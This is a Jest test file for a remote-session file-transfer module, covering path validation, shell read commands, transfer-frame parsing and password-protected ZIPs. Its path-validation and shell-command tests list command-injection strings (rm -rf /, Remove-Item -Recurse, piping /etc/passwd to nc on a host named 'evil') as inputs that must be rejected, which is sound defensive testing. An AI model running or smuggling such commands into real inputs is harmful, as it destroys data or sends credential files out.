/**
 * File transfer tests: path safety, shell fallback commands, download-ready id detection.
 *
 * HAR ground truth (remote_session):
 *   #118 Company.getCompanyCentralizedStorageLimit {companyId, profile:"remoteAccess"} -> 2684354560
 *   #120 POST /storage/remoteAccess, one part name=filename -> {success, files:[{id,url,...}]}
 *   #122 RemoteShellActivity.prepareDownloadingProcess {streamId:"<sid>-<uuid>", path, password:""} -> result:null
 *   stream-message remoteAccessUploadFinished (console v15670 webcomponents) -> files[0].id
 *   #124 GET /storage/remoteAccess/5f0000000000000000000011 -> archive
 */

import {
  validateRemotePath,
  quotePowerShellLiteral,
  buildShellReadCommand,
  toEndpointPath
} from '../../src/orchestrator/remote-session-orchestrator.js';
import {
  parseTransferFinished, parsePushFinished, isValidRemoteArchivePassword, readRemoteArchivePassword, fileNameFromDisposition, sniffArchive
} from '../../src/orchestrator/transfer-frames.js';
import { buildZip, readZip } from '../../src/queue/password-zip.js';

describe('validateRemotePath', () => {
  it.each([
    'C:\\Windows\\System32\\notepad.exe',
    'C:/Windows/System32/drivers/etc/hosts',
    '/var/log/syslog',
    'C:\\Program Files\\App\\log (1).txt',
    '/home/user/~backup/file-1_2.txt'
  ])('accepts %p', path => {
    expect(validateRemotePath(path)).toBe(path);
  });

  it.each([
    ['double quote', 'C:\\a"; calc; "'],
    ['single quote', "/tmp/a'; rm -rf / #"],
    ['backtick', 'C:\\a`whoami`'],
    ['subexpression', 'C:\\$(whoami)'],
    ['variable block', '/tmp/${HOME}'],
    ['pipe', '/etc/passwd | nc evil 1'],
    ['semicolon', '/tmp/a;id'],
    ['ampersand', 'C:\\a & calc'],
    ['redirect', '/tmp/a > /etc/x'],
    ['newline', '/tmp/a\nid'],
    ['carriage return', 'C:\\a\rcalc'],
    ['null byte', '/tmp/a\u0000b'],
    ['parent segment', 'C:\\Windows\\..\\secret'],
    ['empty', '   '],
    ['dollar', 'C:\\$Recycle.Bin\\x'],
    ['percent', 'C:\\%TEMP%\\x'],
    ['unicode left single quote', 'C:\\a\u2018b'],
    ['unicode right single quote', 'C:\\a\u2019; calc'],
    ['unicode double quotes', 'C:\\a\u201Cb\u201D'],
    ['unicode low-9 quote', 'C:\\a\u201Eb'],
    ['non-ASCII letter', 'C:\\caf\u00e9.txt'],
    ['tab', 'C:\\a\tb']
  ])('rejects %s', (_label, path) => {
    expect(() => validateRemotePath(path)).toThrow(/Invalid file path/);
  });
});

describe('quotePowerShellLiteral', () => {
  it("doubles single quotes inside a PowerShell literal", () => {
    expect(quotePowerShellLiteral("C:\\it's")).toBe("'C:\\it''s'");
    expect(quotePowerShellLiteral("''")).toBe("''''''");
  });
});

describe('toEndpointPath', () => {
  it('uses backslashes for Windows endpoints, as the console does', () => {
    expect(toEndpointPath('C:/Windows/System32/notepad.exe', 'powershell')).toBe('C:\\Windows\\System32\\notepad.exe');
    expect(toEndpointPath('C:/Windows/notepad.exe', 'unknown')).toBe('C:\\Windows\\notepad.exe');
  });

  it('leaves POSIX paths alone', () => {
    expect(toEndpointPath('/var/log/syslog', 'posix')).toBe('/var/log/syslog');
  });
});

describe('buildShellReadCommand (DOWNLOAD_VIA_SHELL fallback)', () => {
  it('uses a literal single-quoted path in PowerShell', () => {
    expect(buildShellReadCommand('C:/Windows/win.ini', 'powershell')).toBe("Get-Content -Raw -LiteralPath 'C:\\Windows\\win.ini'");
  });

  it('uses type for cmd.exe and rejects % expansion', () => {
    expect(buildShellReadCommand('C:\\Windows\\win.ini', 'cmd')).toBe('type "C:\\Windows\\win.ini"');
    expect(() => buildShellReadCommand('C:\\%COMSPEC%', 'cmd')).toThrow();
  });

  it('uses cat -- with single quotes on POSIX', () => {
    expect(buildShellReadCommand('/etc/hostname', 'posix')).toBe("cat -- '/etc/hostname'");
  });

  it('infers the shell from the path when the prompt was not recognised', () => {
    expect(buildShellReadCommand('C:\\x.txt', 'unknown')).toMatch(/^Get-Content/);
    expect(buildShellReadCommand('/x.txt', 'unknown')).toMatch(/^cat -- /);
  });

  it('refuses injection attempts', () => {
    expect(() => buildShellReadCommand('C:\\a"; Remove-Item C:\\ -Recurse; "', 'powershell')).toThrow();
    expect(() => buildShellReadCommand("/tmp/a'; id; '", 'posix')).toThrow();
  });
});

const finished = (body: Record<string, unknown>, streamId = 'sid-uuid') =>
  ({ streamId, payload: { type: 'remoteAccessUploadFinished', remoteAccessUploadFinished: body } });

describe('parseTransferFinished (remoteAccessUploadFinished, console v15670)', () => {
  it('success: storage id from centralizedStorage.httpResponse.body.files[0].id, item warnings collected', () => {
    const r = parseTransferFinished(finished({
      status: 'success',
      items: [{ errorCode: 0, pattern: 'C:\\a.txt' }, { errorCode: 313, pattern: 'C:\\b.txt' }],
      centralizedStorage: { httpResponse: { body: { files: [{ id: '5f0000000000000000000011', name: 'remote_shell_H_1.7z' }] } } }
    }));
    expect(r).toMatchObject({ kind: 'success', storageId: '5f0000000000000000000011', fallback: false });
    expect((r as any).warnings).toEqual(['access denied (errorCode 313) for C:\\b.txt']);
  });

  it('gather items failed with errorCode 2 = path missing, permanent', () => {
    const r = parseTransferFinished(finished({ status: 'gather items failed', items: [{ errorCode: 2, pattern: 'C:\\nope.txt' }] }));
    expect(r).toMatchObject({ kind: 'failed', permanent: true, pathMissing: true });
    expect((r as any).error).toMatch(/^Path does not exist on endpoint: .*errorCode 2/);
  });

  it('upload failed: centralizedStorage.error mapped, retryable', () => {
    const r = parseTransferFinished(finished({ status: 'upload failed', centralizedStorage: { error: -1011 } }));
    expect(r).toMatchObject({ kind: 'failed', permanent: false });
    expect((r as any).error).toMatch(/timeout reached \(centralizedStorage.error -1011\)/);
    expect(parseTransferFinished(finished({ status: 'aborted' }))).toMatchObject({ kind: 'failed', permanent: false });
  });

  it('tolerant fallback: a 24-hex id elsewhere inside centralizedStorage only', () => {
    expect(parseTransferFinished(finished({ status: 'success', centralizedStorage: { httpResponse: { body: { file: { id: '5f0000000000000000000011' } } } } })))
      .toMatchObject({ kind: 'success', storageId: '5f0000000000000000000011', fallback: true });
    expect(parseTransferFinished(finished({ status: 'success', endpoint: { id: '5f0000000000000000000015' } })))
      .toMatchObject({ kind: 'failed' });
  });

  it('ignores other frames and shell output', () => {
    expect(parseTransferFinished({ payload: { type: 'data', data: { message: '5f0000000000000000000011' } } }).kind).toBe('none');
    expect(parseTransferFinished({ payload: { type: 'fileReady', data: { fileId: '5f0000000000000000000011' } } }).kind).toBe('none');
    expect(parseTransferFinished(null).kind).toBe('none');
  });
});

describe('parsePushFinished (remoteAccessDownloadFinished)', () => {
  const frame = (items: unknown[]) => ({ payload: { type: 'remoteAccessDownloadFinished', remoteAccessDownloadFinished: { items } } });
  it('all items 0 = delivered', () => {
    expect(parsePushFinished(frame([{ errorCode: 0, to: 'C:\\Temp\\x.exe' }]))).toMatchObject({ kind: 'done', ok: true, delivered: ['C:\\Temp\\x.exe'] });
  });
  it('183 = file exists, permanent', () => {
    expect(parsePushFinished(frame([{ errorCode: 183, to: 'C:\\Temp\\x.exe' }]))).toMatchObject({ kind: 'done', ok: false, permanent: true, errors: ['a file with the same name already exists (errorCode 183) for C:\\Temp\\x.exe'] });
  });
});

describe('archive helpers', () => {
  it('REMOTE_ARCHIVE_PASSWORD must satisfy the console rule', () => {
    expect(isValidRemoteArchivePassword('infected')).toBe(false);
    expect(isValidRemoteArchivePassword('Infected-2026!')).toBe(true);
    const warn = jest.spyOn(console, 'warn').mockImplementation(() => undefined);
    expect(readRemoteArchivePassword({ REMOTE_ARCHIVE_PASSWORD: 'infected' })).toBe('');
    expect(readRemoteArchivePassword({ REMOTE_ARCHIVE_PASSWORD: 'Infected-2026!' })).toBe('Infected-2026!');
    expect(readRemoteArchivePassword({})).toBe('');
    warn.mockRestore();
  });
  it('file name from Content-Disposition, type from magic bytes', () => {
    expect(fileNameFromDisposition('attachment; filename="remote_shell_WS-L0000001_1763300000.7z"')).toBe('remote_shell_WS-L0000001_1763300000.7z');
    expect(fileNameFromDisposition("attachment; filename*=UTF-8''..%2F..%2Fx.zip")).toBe('x.zip');
    expect(fileNameFromDisposition(undefined)).toBeNull();
    expect(sniffArchive(Buffer.from([0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c, 0, 4]))).toMatchObject({ kind: '7z', ext: '.7z' });
    expect(sniffArchive(Buffer.from('PK\x03\x04rest', 'latin1'))).toMatchObject({ kind: 'zip', contentType: 'application/zip' });
    expect(sniffArchive(Buffer.from('plain')).kind).toBe('unknown');
  });
  it('password ZIP round-trips and rejects the wrong password', () => {
    const z = buildZip(Buffer.from('sample bytes'), 'remote_shell_H_1.7z', 'infected');
    expect(readZip(z, 'infected')).toEqual({ name: 'remote_shell_H_1.7z', content: Buffer.from('sample bytes') });
    expect(() => readZip(z, 'nope')).toThrow(/password/);
    expect(z.includes(Buffer.from('sample bytes'))).toBe(false);
    expect(readZip(buildZip(Buffer.from('x'), 'a', ''), '').content.toString()).toBe('x');
  });
  it('a wrong password is always refused, also when it passes the one-byte check (1 in 256 random headers)', () => {
    // 2,000 archives (random headers) against one wrong password meet the check-byte collision about 8 times
    // (none at all: p < 0.001); every one must still be refused as a wrong password. Before, such a collision made
    // the single-archive check above throw 'crc mismatch' about once in 256 runs.
    for (let i = 0; i < 2000; i++) {
      const z = buildZip(Buffer.from('sample bytes'), 'remote_shell_H_1.7z', 'infected');
      expect(() => readZip(z, 'nope')).toThrow(/password/);
    }
  });
});
